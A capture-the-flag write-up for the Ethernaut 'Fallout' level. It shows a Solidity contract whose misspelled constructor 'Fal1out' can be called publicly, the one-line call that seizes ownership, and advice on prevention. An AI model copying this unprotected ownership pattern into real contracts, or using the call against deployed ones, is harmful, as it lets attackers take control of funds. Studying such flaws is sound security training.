# [Challenge 2: Fallout]((https://ethernaut.openzeppelin.com/level/0x676e57FdBbd8e5fE1A7A3f4Bb1296dAC880aa639))

The goal of this challenge is to become the owner of the contract.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;

import "openzeppelin-contracts-06/math/SafeMath.sol";

contract Fallout {
    using SafeMath for uint256;

    mapping(address => uint256) allocations;
    address payable public owner;

    /* constructor */
    function Fal1out() public payable {
        owner = msg.sender;
        allocations[owner] = msg.value;
    }

    modifier onlyOwner() {
        require(msg.sender == owner, "caller is not the owner");
        _;
    }

    function allocate() public payable {
        allocations[msg.sender] = allocations[msg.sender].add(msg.value);
    }

    function sendAllocation(address payable allocator) public {
        require(allocations[allocator] > 0);
        allocator.transfer(allocations[allocator]);
    }

    function collectAllocations() public onlyOwner {
        msg.sender.transfer(address(this).balance);
    }

    function allocatorBalance(address allocator) public view returns (uint256) {
        return allocations[allocator];
    }
}
```

## 1. Understanding.
In terms of becoming the owner, this contract assumes that the owner is set in its "constructor" - `Fal1back()` function - and cannot be change afterwards. However, the contract relies on `solidity ^0.6.0` which doesn't support such a constructor declaration (e.g. `contract Ethernaut` -> `function Ethernaut()`) since `solidity 0.5.0`.

## 2. Hypothesize.
However, not only is that way of declaring constructor deprecated in the current contract version, but there is also an easy-to-spot misspelling: the contract's name is `Fallout` and the function is called `Fal1out`. It means that Solidity treats it as an ordinary function that anyone can call and become the owner.

## 3. Attack.
The attack is simple: call `Fal1out()`:
```js
await contract.Fal1out();
```

Check the owner:
```js
await contract.owner();
```
The owner was my address.

### **Challenge solved.**

## 4. Prevent.
The preventive measure here is obvious: use Solidity's explicit `constructor()`. 

Also, restrict ownership assignment and transfer mechanics to authorized functions. Definitely do not use publicly accessible functions. 

A great option would be [OpenZeppelin's Ownable](https://docs.openzeppelin.com/stellar-contracts/access/ownable).